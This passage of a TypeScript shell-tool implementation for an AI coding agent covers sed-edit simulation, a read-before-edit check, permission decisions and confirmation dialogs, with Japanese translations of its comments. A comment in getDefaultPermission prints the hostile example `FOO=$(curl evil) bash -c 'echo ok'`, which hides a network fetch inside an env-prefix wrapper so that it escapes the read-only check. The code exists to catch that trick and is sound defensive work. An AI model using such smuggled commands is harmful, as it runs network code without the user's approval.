    if (LEADING_ENV_ASSIGNMENT_RE.test(strippedCommand)) {
      return null;
    }
    return parseSedEditCommand(strippedCommand);
  }

  private resolveSedFilePath(filePath: string): string {
    if (path.isAbsolute(filePath)) {
      return filePath;
    }
    const cwd = this.params.directory || this.config.getTargetDir();
    return path.resolve(cwd, filePath);
  }

  // 【補足】「編集前にファイルを読んでいること」を強制するチェック（priorReadEnforcement.ts）。
  // edit ツールと同じく、モデルが内容を確認せずに sed で書き換えるのを防ぐ。未読なら StructuredToolError を投げる。
  private async checkSedPriorRead(filePath: string): Promise<void> {
    if (this.config.getFileReadCacheDisabled()) {
      return;
    }
    const priorReadResult = await checkPriorRead(
      this.config.getFileReadCache(),
      filePath,
      'editing',
    );
    if (!priorReadResult.ok) {
      throw new StructuredToolError(
        priorReadResult.rawMessage,
        priorReadResult.type,
      );
    }
  }

  // 【補足】sed 編集の準備: パス解決 → シンボリックリンクなら拒否（通常のシェル実行にフォールバック）→
  // 事前読み込みチェック → ファイル読み込み → 置換のシミュレーション → 改行コードの扱いを考慮した変更有無判定。
  private async prepareSedEdit(sedInfo: SedEditInfo): Promise<PreparedSedEdit> {
    const filePath = this.resolveSedFilePath(sedInfo.filePath);
    if (fs.lstatSync(filePath).isSymbolicLink()) {
      throw new Error(
        `sed edit target '${filePath}' is a symlink; falling back to shell execution`,
      );
    }
    await this.checkSedPriorRead(filePath);
    const fileSystemService = this.config.getFileSystemService();
    const { content, _meta } = await fileSystemService.readTextFile({
      path: filePath,
    });
    let newContent: string;
    try {
      newContent = applySedSubstitution(content, sedInfo);
    } catch (err) {
      throw new SedEditSimulationError(getErrorMessage(err));
    }

    const meta = {
      ..._meta,
      lineEnding: _meta?.lineEnding ?? detectLineEnding(content),
    };
    // Judge the edit by the content a read-back would return, not by the
    // substitution string: the local writer re-applies CRLF for
    // `lineEnding: 'crlf'` (and for Windows command scripts), so a substitution
    // whose only effect is consuming the trailing `\r` (e.g. `s/.$//` on a CRLF
    // file) would otherwise report an applied edit whose bytes never change.
    // Comparing strings also keeps a BOM or a non-UTF-8 encoding from making
    // the comparison false on a file that did not change. The prediction
    // always assumes the normalization: a write capability says a client *can*
    // write, not how it stores the content, and the in-repo `qwen serve` writer
    // re-applies CRLF, so assuming verbatim would report a false success there.
    //
    // 日本語
    // 編集の有無は置換後の文字列ではなく、読み戻したときに返る内容で判断する。ローカルの書き込み処理は
    // `lineEnding: 'crlf'`（および Windows のコマンドスクリプト）に対して CRLF を付け直すので、末尾の `\r` を
    // 消すだけの置換（例: CRLF ファイルへの `s/.$//`）は、バイトが一切変わらないのに「編集を適用した」と
    // 報告してしまう。文字列で比較することで、BOM や UTF-8 以外のエンコーディングのせいで変更の無いファイルを
    // 「変更あり」と誤判定することも防げる。予測は常に正規化を前提にする。書き込み能力（capability）は
    // クライアントが書き込み「できる」ことを示すだけで、どう保存するかは示さない。リポジトリ内の `qwen serve` の
    // 書き込み処理は CRLF を付け直すので、そのまま保存されると仮定すると誤って成功と報告してしまう。
    const restored =
      meta.lineEnding === 'crlf' || needsCrlfLineEndings(filePath);
    if (
      (restored ? ensureCrlfLineEndings(newContent) : newContent) === content
    ) {
      newContent = content;
    }

    return {
      filePath,
      fileName: path.basename(filePath),
      originalContent: content,
      newContent,
      meta,
    };
  }

  // 【補足】sed 編集の差分表示用データ（unified diff パッチと差分統計）を作る。確認ダイアログと結果表示で使う。
  private makeSedEditDisplay(edit: PreparedSedEdit): FileDiff {
    const diffStat = getDiffStat(
      edit.fileName,
      edit.originalContent,
      edit.newContent,
      edit.newContent,
    );
    return {
      fileDiff: createPatchSmart(
        edit.fileName,
        edit.originalContent,
        edit.newContent,
        'Current',
        'Proposed',
      ),
      fileName: edit.fileName,
      filePath: edit.filePath,
      originalContent: edit.originalContent,
      newContent: edit.newContent,
      diffStat,
    };
  }

  private sedEditError(
    message: string,
    type = ToolErrorType.FILE_WRITE_FAILURE,
  ): ToolResult {
    return {
      llmContent: message,
      returnDisplay: message,
      error: {
        message,
        type,
      },
    };
  }

  // 【補足】sed 編集が中断されたときの結果。中断理由がタイムアウトなら EXECUTION_TIMEOUT エラー、
  // それ以外（ユーザーのキャンセル）ならエラー無しの「キャンセルされた」結果を返す。
  private sedEditCancelledResult(
    signal: AbortSignal,
    effectiveTimeout: number,
  ): ToolResult {
    if (getAbortReasonName(signal) === 'TimeoutError') {
      const message = `Command timed out after ${effectiveTimeout}ms before it could complete.`;
      const detail = `${message} There was no output before it timed out.`;
      return {
        llmContent: detail,
        returnDisplay: detail,
        error: {
          message,
          type: ToolErrorType.EXECUTION_TIMEOUT,
        },
      };
    }
    return {
      llmContent: 'Command was cancelled by user before it could complete.',
      returnDisplay: 'Command cancelled by user.',
    };
  }

  // 【補足】非同期処理 operation を、中断シグナル（AbortSignal）と競争させて待つヘルパー。
  // abort イベントが先に来たら SedEditCancelledError で reject し、処理が先に終わればその結果で resolve する。
  // どちらの場合もイベントリスナーを外してリークを防ぐ。operation 自体は止められない（結果を待たなくなるだけ）点に注意。
  private waitForSedOperation<T>(
    operation: () => Promise<T>,
    signal: AbortSignal,
  ): Promise<T> {
    if (signal.aborted) {
      return Promise.reject(new SedEditCancelledError());
    }

    return new Promise<T>((resolve, reject) => {
      const onAbort = () => {
        reject(new SedEditCancelledError());
      };
      const removeAbortListener = () => {
        signal.removeEventListener('abort', onAbort);
      };
      signal.addEventListener('abort', onAbort, { once: true });
      let operationPromise: Promise<T>;
      try {
        operationPromise = operation();
      } catch (err) {
        removeAbortListener();
        reject(err);
        return;
      }
      operationPromise.then(
        (value) => {
          removeAbortListener();
          resolve(value);
        },
        (err: unknown) => {
          removeAbortListener();
          reject(err);
        },
      );
    });
  }

  // 【補足】sed 編集を内部で実行する本体。手順:
  // 1. prepareSedEdit で再度ファイルを読み、置換をシミュレート（失敗の種類ごとに適切な ToolErrorType で返す）
  // 2. 確認時と内容が変わっていたら FILE_CHANGED_SINCE_READ で中止
  // 3. 確認ダイアログでユーザーが内容を修正していれば、その内容（confirmedSedNewContent）を採用
  // 4. ファイル履歴（巻き戻し用バックアップ）の記録 → 書き込み → 帰属情報の記録 → 読み込みキャッシュ更新
  // 各段階で中断シグナルを確認し、書き込み開始後は中断せず完了まで待つ。
  private async executeSedEdit(
    sedInfo: SedEditInfo,
    signal: AbortSignal,
    effectiveTimeout: number,
  ): Promise<ToolResult> {
    let edit: PreparedSedEdit;
    try {
      edit = await this.waitForSedOperation(
        () => this.prepareSedEdit(sedInfo),
        signal,
      );
    } catch (err) {
      const filePath = this.resolveSedFilePath(sedInfo.filePath);
      if (err instanceof SedEditCancelledError) {
        return this.sedEditCancelledResult(signal, effectiveTimeout);
      }
      if (err instanceof SedEditSimulationError) {
        const message = `Error simulating sed edit for file '${filePath}': ${err.message}`;
        return this.sedEditError(
          message,
          ToolErrorType.EDIT_PREPARATION_FAILURE,
        );
      }
      if (err instanceof StructuredToolError) {
        return this.sedEditError(err.message, err.errorType);
      }
      const message = `Error reading file for sed edit '${filePath}': ${getErrorMessage(err)}`;
      return this.sedEditError(
        message,
        isNodeError(err) && err.code === 'ENOENT'
          ? ToolErrorType.FILE_NOT_FOUND
          : ToolErrorType.READ_CONTENT_FAILURE,
      );
    }

    if (
      this.preparedSedEdit?.filePath === edit.filePath &&
      this.preparedSedEdit.originalContent !== edit.originalContent
    ) {
      return this.sedEditError(
        `File changed since sed edit confirmation: ${edit.filePath}. Please re-read the file and retry.`,
        ToolErrorType.FILE_CHANGED_SINCE_READ,
      );
    }

    if (
      this.preparedSedEdit?.filePath === edit.filePath &&
      this.confirmedSedNewContent !== undefined
    ) {
      edit = {
        ...edit,
        newContent: this.confirmedSedNewContent,
      };
    }

    if (edit.originalContent === edit.newContent) {
      const message = `sed edit made no changes to ${edit.filePath}.`;
      return {
        llmContent: message,
        returnDisplay: message,
      };
    }

    const display = this.makeSedEditDisplay(edit);
    let fileHistoryBackupRecorded = false;
    const userModifiedSedContent = this.confirmedSedNewContent !== undefined;

    try {
      if (signal.aborted) {
        return this.sedEditCancelledResult(signal, effectiveTimeout);
      }
      try {
        await this.waitForSedOperation(
          () => this.config.getFileHistoryService().trackEdit(edit.filePath),
          signal,
        );
        fileHistoryBackupRecorded = true;
      } catch (err) {
        if (err instanceof SedEditCancelledError) {
          return this.sedEditCancelledResult(signal, effectiveTimeout);
        }
        debugLogger.warn(
          `file history trackEdit failed for sed edit ${edit.filePath}: ${getErrorMessage(err)}`,
        );
        // File history is best-effort; never block shell-compatible edits.
        // ファイル履歴はベストエフォート。シェル互換の編集を決して妨げない。
      }

      if (signal.aborted) {
        return this.sedEditCancelledResult(signal, effectiveTimeout);
      }
      // writeTextFile is not cancellation-aware; once the write starts, await
      // it so the result reflects the on-disk state instead of a stale cancel.
      // writeTextFile は中断に対応していない。書き込みが始まったら完了まで待ち、古いキャンセル状態ではなく
      // ディスク上の実際の状態を結果に反映させる。
      await this.config.getFileSystemService().writeTextFile({
        path: edit.filePath,
        content: edit.newContent,
        toolWriteOrigin: 'shell_sed_edit',
        _meta: edit.meta,
      });

      if (!userModifiedSedContent) {
        try {
          CommitAttributionService.getInstance().recordEdit(
            edit.filePath,
            edit.originalContent,
            edit.newContent,
          );
        } catch (err) {
          debugLogger.warn(
            `commit attribution recordEdit failed for sed edit ${edit.filePath}: ${getErrorMessage(err)}`,
          );
          // Attribution is diagnostic metadata; the sed edit already succeeded.
          // 帰属情報は診断用のメタデータであり、sed 編集自体はすでに成功している。
        }
      }

      try {
        const postWriteStats = fs.statSync(edit.filePath);
        this.config
          .getFileReadCache()
          .recordWrite(edit.filePath, postWriteStats);
      } catch (err) {
        debugLogger.warn(
          `file read cache recordWrite failed for sed edit ${edit.filePath}: ${getErrorMessage(err)}`,
        );
        // Non-fatal: a future read can refresh the cache from disk.
        // 致命的ではない: 後の読み込みでディスクからキャッシュを更新できる。
      }

      return {
        llmContent: `sed edit applied to ${edit.filePath}.`,
        returnDisplay: display,
      };
    } catch (err) {
      if (err instanceof SedEditCancelledError) {
        return this.sedEditCancelledResult(signal, effectiveTimeout);
      }
      if (fileHistoryBackupRecorded) {
        debugLogger.warn(
          `sed edit write failed after file history backup was recorded for ${edit.filePath}: ${getErrorMessage(err)}`,
        );
      }
      let type = ToolErrorType.FILE_WRITE_FAILURE;
      let message = `Error writing sed edit to file '${edit.filePath}': ${getErrorMessage(err)}`;
      if (isNodeError(err)) {
        if (err.code === 'EACCES') {
          type = ToolErrorType.PERMISSION_DENIED;
          message = `Permission denied writing sed edit to file: ${edit.filePath} (${err.code})`;
        } else if (err.code === 'ENOSPC') {
          type = ToolErrorType.NO_SPACE_LEFT;
          message = `No space left on device while writing sed edit to file: ${edit.filePath} (${err.code})`;
        } else if (err.code === 'EISDIR') {
          type = ToolErrorType.TARGET_IS_DIRECTORY;
          message = `Sed edit target is a directory, not a file: ${edit.filePath} (${err.code})`;
        }
      }
      return this.sedEditError(message, type);
    }
  }

  // 【補足】UI に表示する 1 行説明（コマンド本体 + [in ディレクトリ] + [background]/[timeout] + (説明)）を組み立てる。
  getDescription(): string {
    let description = `${this.params.command}`;
    // append optional [in directory]
    // note description is needed even if validation fails due to absolute path
    // 任意の [in ディレクトリ] を追記する。
    // 注: 絶対パスが原因で検証が失敗した場合でも説明文は必要。
    if (this.params.directory) {
      description += ` [in ${this.params.directory}]`;
    }
    // append background indicator
    // バックグラウンド実行の印を追記する。
    if (this.params.is_background) {
      description += ` [background]`;
    } else if (this.params.timeout) {
      // append timeout for foreground commands
      // フォアグラウンドコマンドにはタイムアウトを追記する。
      description += ` [timeout: ${this.params.timeout}ms]`;
    }
    // append optional (description), replacing any line breaks with spaces
    // 任意の (説明) を、改行を空白に置き換えて追記する。
    if (this.params.description) {
      description += ` (${this.params.description.replace(/\n/g, ' ')})`;
    }
    return description;
  }

  private isDirectoryOutsideWorkspace(): boolean {
    return (
      !!this.params.directory &&
      !this.config
        .getWorkspaceContext()
        .isPathWithinWorkspace(this.params.directory)
    );
  }

  /**
   * AST-based permission check for the shell command.
   * - An explicit `directory` outside the workspace → 'ask'
   * - Substitution-bearing commands (any form, including inside an
   *   env-prefix wrapper that `stripShellWrapper` would discard) → 'ask'
   * - Read-only commands (via AST analysis) → 'allow'
   * - All other commands → 'ask'
   *
   * 日本語
   * シェルコマンドに対する AST ベースの権限判定。
   * - ワークスペース外を明示的に指す `directory` → 'ask'
   * - 置換（コマンド置換など）を含むコマンド（`stripShellWrapper` が捨ててしまう env 接頭辞ラッパー内も
   *   含め、どの形でも）→ 'ask'
   * - 読み取り専用コマンド（AST 解析による）→ 'allow'
   * - それ以外のコマンドすべて → 'ask'
   * 【補足】ここで返すのは「既定の」権限。ユーザー設定の許可/拒否ルールや承認モード（YOLO 等）との合成は
   * 呼び出し側（ツールスケジューラ / PermissionManager）で行われる。
   */
  override async getDefaultPermission(): Promise<PermissionDecision> {
    // 【補足】サンドボックス実行時は常に確認を求める。
    if (this.config.getShellExecutionSandbox?.()) return 'ask';
    // Like read_file outside the workspace: ask rather than reject at build
    // time, so an approval (or YOLO) can let it run.
    // ワークスペース外の read_file と同様、構築時に拒否するのではなく確認を求める。
    // これにより承認（または YOLO）で実行できる。
    if (this.isDirectoryOutsideWorkspace()) return 'ask';
    // Gate on the RAW command before `stripShellWrapper` runs.
    // `stripShellWrapper` drops leading env-assignment tokens AND
    // unwraps `bash -c '...'` to its inner script — so for
    // `FOO=$(curl evil) bash -c 'echo ok'` the stripped form is just
    // `echo ok`, which the AST classifies as read-only. Without this
    // gate the command auto-executes silently with no confirmation
    // dialog and no warning. See PR #4386 R6 (cid 3298521039).
    //
    // 日本語
    // `stripShellWrapper` を通す前の「生の」コマンドで判定する。`stripShellWrapper` は先頭の環境変数代入トークンを
    // 落とし、`bash -c '...'` を内側のスクリプトに展開するので、`FOO=$(curl evil) bash -c 'echo ok'` の
    // 除去後の形はただの `echo ok` になり、AST は読み取り専用と分類してしまう。このゲートが無いと、
    // そのコマンドは確認ダイアログも警告も無しに黙って自動実行される。PR #4386 R6（cid 3298521039）参照。
    // 【補足】セキュリティ上重要な分岐（コマンドインジェクションの見逃し防止）。
    if (hasShellSubstitution(this.params.command)) {
      return 'ask';
    }

    const command = stripShellWrapper(this.params.command);

    // AST-based read-only detection
    // AST ベースの読み取り専用判定（失敗したら安全側の 'ask' にフォールバック）。
    try {
      const isReadOnly = await isShellCommandReadOnlyASTInDirectory(
        command,
        this.params.directory || this.config.getTargetDir(),
      );
      if (isReadOnly) {
        return 'allow';
      }
    } catch (e) {
      debugLogger.warn('AST read-only check failed, falling back to ask:', e);
    }

    return 'ask';
  }

  /**
   * Constructs confirmation dialog details for a shell command that needs
   * user approval.  For compound commands (e.g. `cd foo && npm run build`),
   * sub-commands that are already allowed (read-only) are excluded from both
   * the displayed root-command list and the suggested permission rules.
   *
   * 日本語
   * ユーザー承認が必要なシェルコマンドについて、確認ダイアログの詳細情報を組み立てる。複合コマンド
   * （例: `cd foo && npm run build`）では、すでに許可されている（読み取り専用の）サブコマンドは、表示する
   * ルートコマンド一覧と提案する権限ルールの両方から除外する。
   * 【補足】sed 編集として解釈できる場合は、'exec' ではなく 'edit' 型（差分表示付き）の確認情報を返す。
   * プレビューに失敗した場合は警告付きで通常の 'exec' 確認にフォールバックする。
   */
  override async getConfirmationDetails(
    _abortSignal: AbortSignal,
  ): Promise<ToolCallConfirmationDetails> {
    const command = stripShellWrapper(this.params.command);
    const pm = this.config.getPermissionManager?.();
    const cwd = this.params.directory || this.config.getTargetDir();
    const sedInfo = this.getSedEditInfo();
    let sedEditPreviewWarning: string | undefined;

    if (sedInfo) {
      try {
        const edit = await this.prepareSedEdit(sedInfo);
        this.preparedSedEdit = edit;
        this.confirmedSedNewContent = undefined;
        this.sedEditPreviewFailed = false;
        const display = this.makeSedEditDisplay(edit);
        const confirmationDetails: ToolEditConfirmationDetails = {
          type: 'edit',
          title: `Confirm Sed Edit: ${shortenPath(makeRelative(edit.filePath, this.config.getTargetDir()))}`,
          fileName: edit.fileName,
          filePath: edit.filePath,
          fileDiff: display.fileDiff,
          originalContent: edit.originalContent,
          newContent: edit.newContent,
          hideModify: true,
          onConfirm: async (
            outcome: ToolConfirmationOutcome,
            payload?: ToolConfirmationPayload,
          ) => {
            if (payload?.newContent !== undefined) {
              this.confirmedSedNewContent = payload.newContent;
            }
            if (outcome === ToolConfirmationOutcome.ProceedAlways) {
              this.config.setApprovalMode(ApprovalMode.AUTO_EDIT);
            }
          },
        };
        return confirmationDetails;
      } catch (err) {
        if (err instanceof StructuredToolError) {
          throw err;
        }
        this.sedEditPreviewFailed = true;
        sedEditPreviewWarning =
          'Sed edit preview unavailable; showing raw shell command confirmation.';
        debugLogger.warn(
          `sed edit preview failed, falling back to exec confirmation: ${getErrorMessage(err)}`,
        );
      }
    }

    // Split compound command and filter out already-allowed (read-only) sub-commands
    // 複合コマンドを分割し、すでに許可されている（読み取り専用の）サブコマンドを除外する。
    const subCommands = splitCommands(command);
    const confirmableSubCommands: string[] = [];
    for (const sub of subCommands) {
      if (this.config.getShellExecutionSandbox?.()) {
        confirmableSubCommands.push(sub);
        continue;
      }
      let isReadOnly = false;
      try {
        isReadOnly = await isShellCommandReadOnlyASTInDirectory(sub, cwd);
      } catch {
        // conservative: treat unknown commands as requiring confirmation
        // 保守的に: 判定できないコマンドは確認が必要なものとして扱う。
      }

      if (isReadOnly) {
        continue;
      }

      if (pm) {
        try {
          if ((await pm.isCommandAllowed(sub, cwd)) === 'allow') {
            continue;
          }
        } catch (e) {
          debugLogger.warn('PermissionManager command check failed:', e);
        }
      }

      confirmableSubCommands.push(sub);
    }

    // Fallback to all sub-commands if everything was filtered out (shouldn't
    // normally happen since getDefaultPermission already returned 'ask').
    // すべて除外された場合は全サブコマンドにフォールバックする（getDefaultPermission がすでに 'ask' を
    // 返しているので、通常は起きない）。
    const effectiveSubCommands =
      confirmableSubCommands.length > 0 ? confirmableSubCommands : subCommands;

    const rootCommands = [
      ...new Set(
        effectiveSubCommands
          .map((c) => getCommandRoot(c))
          .filter((c): c is string => !!c),
      ),
    ];

    // Extract minimum-scope permission rules only for sub-commands that
    // actually need confirmation.
    // 実際に確認が必要なサブコマンドについてだけ、最小スコープの権限ルールを抽出する。
    // 【補足】ルールは `Bash(git clone *)` のような形式（extractCommandRules の結果を Bash(...) で包む）で、「常に許可」を選んだときに保存される候補になる。
    let permissionRules: string[] = [];
    try {
      const allRules: string[] = [];
      for (const sub of effectiveSubCommands) {
        const rules = await extractCommandRules(sub);
        allRules.push(...rules);
      }
      permissionRules = [...new Set(allRules)].map((rule) => `Bash(${rule})`);
    } catch (e) {
      debugLogger.warn('Failed to extract command rules:', e);
    }

    // Flag command substitution ($(), backticks, <(), >()) so the user
    // sees a visible warning in the confirmation dialog. We surface this
    // as an informational warning rather than denying outright; the deny
    // path was inconsistent and could not be overridden by YOLO mode
    // (see issue #4093). Substitution is detected on both the stripped
    // and original command so wrappers like `bash -c "..."` are checked
    // along with their inner contents.
    //
    // 日本語
    // コマンド置換（$()、バッククォート、<()、>()）に印を付け、確認ダイアログで目に見える警告を出す。
    // 完全に拒否するのではなく情報としての警告にしている。拒否経路は一貫性が無く、YOLO モードでも
    // 上書きできなかったため（issue #4093 参照）。置換は除去後と元のコマンドの両方で検出するので、
    // `bash -c "..."` のようなラッパーも内側の内容と合わせてチェックされる。
    const warnings = [
      ...(buildShellExecWarnings(command, this.params.command) ?? []),
      ...(sedEditPreviewWarning ? [sedEditPreviewWarning] : []),
      ...(this.params.directory && this.isDirectoryOutsideWorkspace()
        ? [buildOutsideWorkspaceWarning(this.params.directory)]
        : []),
    ];

    const confirmationDetails: ToolExecuteConfirmationDetails = {
      type: 'exec',
      title: 'Confirm Shell Command',
      command: this.params.command,
      rootCommand: rootCommands.join(', '),
      permissionRules,
      onConfirm: async (
        _outcome: ToolConfirmationOutcome,
        _payload?: ToolConfirmationPayload,
      ) => {
        // No-op: persistence is handled by coreToolScheduler via PM rules
        // 何もしない: 許可の永続化は coreToolScheduler が PermissionManager のルール経由で行う。
      },
    };
    if (warnings.length > 0) {
      confirmationDetails.warnings = warnings;
    }
    return confirmationDetails;
  }

  // 【補足】ツール実行のエントリポイント（ツールスケジューラ packages/core/src/core/coreToolScheduler.ts から呼ばれる）。
  // 引数:
  // - signal: ユーザーのキャンセル用中断シグナル
  // - updateOutput: 実行中のライブ出力を UI へ渡すコールバック
  // - shellExecutionConfig: PTY 幅・高さなどの実行設定
  // - setPidCallback: 起動した子プロセスの PID を通知
  // - setPromoteAbortControllerCallback: Ctrl+B による「バックグラウンドへの昇格」用 AbortController を UI に渡す
  // - canPromoteForegroundShell: 昇格が可能な状況かを問い合わせる関数
  // - rawCapture: 生出力の取り込み先（任意）
  // 大まかな流れ: キャンセル確認 → バックグラウンドなら executeBackground → タイムアウト計算と合成シグナル作成 →
  // sed 編集なら内部処理 → 帰属情報付与 → git HEAD / PR 状態のスナップショット → 実行 → 結果整形。
  async execute(
    signal: AbortSignal,
    updateOutput?: (output: ToolResultDisplay) => void,
    shellExecutionConfig?: ShellExecutionConfig,
    setPidCallback?: (pid: number) => void,
    setPromoteAbortControllerCallback?: (
      ac: AbortController | undefined,
    ) => void,
    canPromoteForegroundShell?: () => boolean,
    rawCapture?: ShellRawCaptureSink,
  ): Promise<ToolResult> {
    const strippedCommand = stripShellWrapper(this.params.command);

    if (signal.aborted) {
      return {
        llmContent: 'Command was cancelled by user before it could start.',
        returnDisplay: 'Command cancelled by user.',
      };
    }

    if (this.params.is_background) {
      return this.executeBackground(signal, shellExecutionConfig);
    }

    // Precedence: an explicit per-call `timeout` wins; otherwise fall back
    // to the configured `tools.shell.defaultTimeoutMs` setting; otherwise
    // the built-in default. A value of 0 disables the timeout, but only at
    // the settings/default level — the per-call `timeout` param is validated
    // to be > 0 by `validateToolParamValues`, so 0 never arrives that way.
    //
    // 日本語
    // 優先順位: 呼び出しごとの明示的な `timeout` が最優先。無ければ設定 `tools.shell.defaultTimeoutMs`、
    // それも無ければ組み込みの既定値。0 はタイムアウト無効を意味するが、それは設定/既定値レベルの話で、
    // 呼び出しごとの `timeout` パラメータは `validateToolParamValues` で > 0 に検証されるので 0 は来ない。
    // 【補足】`??`（Null 合体演算子）は左辺が null/undefined のときだけ右辺を使う（0 は採用される点が `||` と異なる）。
    const effectiveTimeout =
      this.params.timeout ??
      this.config.getShellDefaultTimeoutMs() ??
      DEFAULT_FOREGROUND_TIMEOUT_MS;
    debugLogger.debug('resolved foreground shell timeout', {
      perCallTimeout: this.params.timeout ?? null,
      configuredDefault: this.config.getShellDefaultTimeoutMs() ?? null,
      effectiveTimeout,
    });

    // Create combined signal with timeout AND promote-trigger for
    // foreground execution. The promoteAbortController is exposed to
    // the caller (the future Ctrl+B keybind handler in PR-3) via
    // `setPromoteAbortControllerCallback`. When the keybind fires
    // `promoteAbortController.abort({ kind: 'background', shellId })`,
    // ShellExecutionService detects the discriminated reason and
    // returns `result.promoted: true` instead of killing the child —
    // see #3842 / #3886 for the foundation.
    //
    // 日本語
    // フォアグラウンド実行用に、タイムアウトと昇格トリガーを合成したシグナルを作る。promoteAbortController は
    // `setPromoteAbortControllerCallback` 経由で呼び出し側（PR-3 の Ctrl+B キーバインドハンドラ）に公開される。
    // キーバインドが `promoteAbortController.abort({ kind: 'background', shellId })` を発火すると、
    // ShellExecutionService は判別可能な中断理由を検出し、子プロセスを kill する代わりに
    // `result.promoted: true` を返す — 基盤については #3842 / #3886 を参照。
    // 【補足】AbortSignal.any([...]) は、渡したシグナルのどれかが中断されたら中断される合成シグナルを作る。
    const promoteAbortController = new AbortController();
    let combinedSignal = AbortSignal.any([
      signal,
      promoteAbortController.signal,
    ]);
    let timeoutSignalStartedAt: number | null = null;
    if (effectiveTimeout) {
      timeoutSignalStartedAt = Date.now();
      const timeoutSignal = AbortSignal.timeout(effectiveTimeout);
      combinedSignal = AbortSignal.any([
        signal,
        timeoutSignal,
        promoteAbortController.signal,
      ]);
    }

    // 【補足】sed 編集として扱える場合: 確認ダイアログで準備済みなら内部編集を実行。準備されていない
    // （自動承認などで確認を経なかった）場合は、事前読み込みチェックだけ行って通常のシェル実行にフォールバックする。
    const sedInfo = this.getSedEditInfo();
    if (sedInfo && !this.sedEditPreviewFailed) {
      if (this.preparedSedEdit) {
        debugLogger.debug('executing simulated sed edit', {
          command: this.params.command,
        });
        return this.executeSedEdit(sedInfo, combinedSignal, effectiveTimeout);
      }
      try {
        await this.checkSedPriorRead(this.resolveSedFilePath(sedInfo.filePath));
      } catch (err) {
        if (err instanceof StructuredToolError) {
          return this.sedEditError(err.message, err.errorType);
        }
        throw err;
      }
      debugLogger.debug(
        'falling back to shell execution for sed edit without prepared preview',
        { command: this.params.command },
      );
    }

    // Add co-author to git commit commands and Qwen Code attribution to
    // `gh pr create` bodies. Both wrappers are no-ops on commands they
    // don't recognise. Apply to the *trimmed original* (not strippedCommand)
    // so leading env assignments and shell wrappers (`FOO=bar bash -c '...'`)
    // are preserved through to execution; the rewriters operate at the
    // top-level shell layer and become no-ops when the commit hides
    // inside a wrapper.
    //
    // 日本語
    // git commit コマンドに共同作成者（co-author）を、`gh pr create` の本文に Qwen Code の帰属表示を追加する。
    // どちらのラッパーも認識しないコマンドには何もしない。strippedCommand ではなく「trim しただけの元の」
    // コマンドに適用するので、先頭の環境変数代入やシェルラッパー（`FOO=bar bash -c '...'`）は実行まで
    // 保持される。書き換え処理はトップレベルのシェル層で動き、コミットがラッパー内に隠れている場合は何もしない。
    // 【補足】サンドボックス実行時は書き換えを行わない。
    const processedCommand = this.config.getShellExecutionSandbox?.()
      ? this.params.command.trim()
      : this.addAttributionToPR(
          this.addCoAuthorToGitCommit(this.params.command.trim()),
        );
    const commandToExecute = processedCommand;
    const cwd = this.params.directory || this.config.getTargetDir();

    // Snapshot HEAD before running so attachCommitAttribution can detect
    // commit creation by HEAD movement instead of trusting the shell
    // exit code (which is unreliable for compound commands).
    //
    // Synchronous capture via `execFileSync`: a fire-and-forget async
    // rev-parse can resolve AFTER a fast-cached `git commit` moves
    // HEAD (real race seen on slow filesystems / heavy contention),
    // leaving preHead === postHead and silently skipping the
    // attribution note. ~10–50ms event-loop block per commit-shaped
    // command, only when `commitCtx.hasCommit` is true.
    //
    // We act on `gitCommitContext` rather than a raw regex so quoted
    // text like `echo "git commit"` doesn't trigger snapshot/notes,
    // and so attribution still runs after a `git commit && cd ..`
    // chain (which would have failed an "any cd anywhere" gate).
    //
    // 日本語
    // 実行前に HEAD のスナップショットを取り、attachCommitAttribution がシェルの終了コード（複合コマンドでは
    // 当てにならない）を信用するのではなく、HEAD の移動でコミット作成を検出できるようにする。
    //
    // `execFileSync` による同期取得: 投げっぱなしの非同期 rev-parse だと、キャッシュの効いた高速な
    // `git commit` が HEAD を動かした「後」に解決されることがあり（遅いファイルシステムや高負荷時に
    // 実際に起きた競合）、preHead === postHead となって帰属 note が黙ってスキップされる。
    // コミットらしいコマンドにつき 10〜50ms 程度イベントループをブロックするが、`commitCtx.hasCommit` が
    // true のときだけである。
    //
    // 生の正規表現ではなく `gitCommitContext` で判断するので、`echo "git commit"` のようなクォート内の
    // テキストではスナップショットや note が発動せず、`git commit && cd ..` のようなチェーン（「どこかに
    // cd があれば不可」というゲートなら失敗する）の後でも帰属付与が動く。
    const commitCtx = gitCommitContext(strippedCommand, cwd);
    // Capture HEAD only when the commit will actually be attributed in our
    // cwd: that's the only consumer (the `attributableInCwd` branch below
    // feeds `preHead` into `attachCommitAttribution` and passes the full
    // state to promoted-path registration). For non-attributable hasCommit
    // cases (`cd /elsewhere && git commit`, `git -C /other commit`), no
    // consumer reads HEAD and the ~10–50 ms execFileSync is dead work that
    // just blocks the event loop before the user's real command spawns.
    // Registration must never run against a failed probe —
    // `head.sha !== preHead` would be trivially true and exempt whatever
    // HEAD happens to be there (the fail-open #12463's regression row ②
    // pins). An unborn HEAD is represented separately from that failure.
    //
    // 日本語
    // HEAD を取得するのは、コミットが実際に cwd で帰属付与される場合だけ。それが唯一の利用者である
    // （下の `attributableInCwd` 分岐が `preHead` を `attachCommitAttribution` に渡し、昇格経路の登録にも
    // 状態一式を渡す）。帰属付与できない hasCommit のケース（`cd /elsewhere && git commit`、
    // `git -C /other commit`）では HEAD を読む利用者がおらず、10〜50ms の execFileSync はユーザーの本当の
    // コマンドが起動する前にイベントループをブロックするだけの無駄な処理になる。
    // 登録処理は、失敗した取得結果に対して決して実行してはならない — `head.sha !== preHead` が自明に真になり、
    // そこにたまたまある HEAD を免除してしまう（#12463 の回帰テスト行 ② が固定している fail-open）。
    // まだコミットの無い（unborn）HEAD は、その失敗とは別に表現する。
    const headBeforeCommand: GitHeadBeforeCommand | null =
      !this.config.getShellExecutionSandbox?.() && commitCtx.attributableInCwd
        ? this.getGitHeadBeforeCommand(cwd)
        : null;
    const preHead = headBeforeCommand?.sha ?? null;

    // Snapshot the attribution inputs BEFORE spawn so bindGhPrCreate can
    // tell a run that CREATED a PR from one that merely RESOLVED the
    // branch's existing PR: the retry shape `gh pr create --fill || gh pr
    // view` exits 0 through the view segment and prints the existing URL,
    // and post-run gh resolution alone cannot distinguish the two. The
    // branch name and repo identity pin what may legitimately differ
    // post-run — a mid-command branch switch or origin retarget resolves a
    // PR this run did not create. Awaited before spawn so every snapshot
    // strictly precedes the command.
    //
    // 日本語
    // 帰属処理の入力を起動「前」にスナップショットし、bindGhPrCreate が「PR を作成した」実行と「ブランチの
    // 既存 PR を解決しただけ」の実行を区別できるようにする。再試行形の `gh pr create --fill || gh pr view` は
    // view セグメント経由で終了コード 0 になり既存の URL を表示するので、実行後の gh 解決だけでは両者を
